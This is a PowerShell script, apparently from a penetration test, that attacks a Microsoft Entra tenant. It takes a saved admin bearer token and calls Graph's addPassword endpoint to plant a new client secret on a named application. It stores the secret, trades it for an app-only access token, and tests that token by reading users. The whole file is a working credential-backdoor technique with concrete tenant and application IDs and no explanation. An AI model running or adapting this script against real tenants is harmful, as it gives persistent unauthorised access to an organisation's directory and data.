$ErrorActionPreference='Continue'
$T='074e3f93-4944-43f3-9f8d-6847e6bd7e04'
$G='https://graph.microsoft.com/v1.0'
$t=(Get-Content 'C:\Temp\adm2.tok' -Raw).Trim()
$h=@{Authorization='Bearer '+$t}
$body=@{passwordCredential=@{displayName='pentest-i251'}} | ConvertTo-Json -Depth 4
try{
  $r2=Invoke-WebRequest -Method Post -Uri "$G/applications/5e40f32a-d206-4c88-a4de-12b4536a1056/addPassword" -Headers $h -Body $body -ContentType 'application/json' -TimeoutSec 45 -UseBasicParsing
  $o=$r2.Content | ConvertFrom-Json
  Set-Content -Path 'C:\Temp\sv.secret' -Value $o.secretText -NoNewline
  "ADD_OK keyId=" + $o.keyId + ' len=' + $o.secretText.Length
}catch{
  "ADD_STATUS " + [int]$_.Exception.Response.StatusCode
  $sr=New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream()); "ADD_BODY " + $sr.ReadToEnd()
}
if(Test-Path 'C:\Temp\sv.secret'){
  $sec=(Get-Content 'C:\Temp\sv.secret' -Raw).Trim()
  $b2=@{grant_type='client_credentials';client_id='a79f1031-ecdd-40a2-a2b6-ee49af3f20bd';client_secret=$sec;scope='https://graph.microsoft.com/.default'}
  try{
    $a=Invoke-RestMethod -Method Post -Uri "https://login.microsoftonline.com/$T/oauth2/v2.0/token" -Body $b2 -TimeoutSec 40
    Set-Content -Path 'C:\Temp\sv.tok' -Value $a.access_token -NoNewline
    "APPTOK len=" + $a.access_token.Length
    $ah=@{Authorization='Bearer '+$a.access_token}
    $me=Invoke-RestMethod -Uri "$G/users?`$top=1&`$select=id,displayName,userPrincipalName" -Headers $ah -TimeoutSec 30
    "GRAPH_OK " + $me.value[0].userPrincipalName
  }catch{ "TOKERR " + $_.ErrorDetails.Message; if($_.Exception.Response){ $sr=New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream()); "TOKBODY " + $sr.ReadToEnd() } }
}
"== END"
